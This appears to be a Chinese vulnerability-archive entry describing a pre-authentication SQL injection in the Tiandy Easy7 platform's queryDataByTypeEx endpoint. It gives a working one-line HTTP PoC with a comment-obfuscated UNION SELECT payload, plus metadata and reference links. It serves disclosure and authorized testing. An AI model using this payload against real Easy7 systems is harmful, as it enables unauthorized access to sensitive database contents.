---
title: 天地伟业Easy7 queryDataByTypeEx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-10-14'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10265.html
biupoc_url: https://poc.biu.life/ti/Pwiq3eYD5OL0A5XMQNtiCV6ezAkMQbDPgm61ysqLzgjAs_0UeLpoqNUieQxx_FV04P8j-Jm9SnMaurnDKFWPhjwEvmFQihhoo5pdIiKi
references:
- https://mrxn.net/jswz/easy7-workbook-queryDataByTypeEx-sqli.html
- https://www.gm7.org/archives/93921
- https://ddpoc.com/DVB-2025-10265.html
- https://cn-sec.com/archives/5203763.html
- https://www.wlaqsys.com/archives/12660
- https://seclens.info/bulletins/264597
---

# 天地伟业Easy7 queryDataByTypeEx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Pwiq3eYD5OL0A5XMQNtiCV6ezAkMQbDPgm61ysqLzgjAs_0UeLpoqNUieQxx_FV04P8j-Jm9SnMaurnDKFWPhjwEvmFQihhoo5pdIiKi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-10-14
- **PoC 状态**：Public

## 描述

天地伟业Easy7平台存在前台SQL注入漏洞，攻击者可获取数据库敏感信息

## PoC

```http
GET /Easy7/rest/workbook/queryDataByTypeEx?tabname=/*!TAB_WORKBOOK_TYPE*/where/**/1=1/**/union/**/select/**/md5(1),1 HTTP/1.1
```

独立文件：[`pocs/2025/2025_天地伟业easy7-querydatabytypeex-sql注入漏洞.http`](../../pocs/2025/2025_天地伟业easy7-querydatabytypeex-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10265.html
- https://mrxn.net/jswz/easy7-workbook-queryDataByTypeEx-sqli.html
- https://www.gm7.org/archives/93921
- https://ddpoc.com/DVB-2025-10265.html
- https://cn-sec.com/archives/5203763.html
- https://www.wlaqsys.com/archives/12660
- https://seclens.info/bulletins/264597
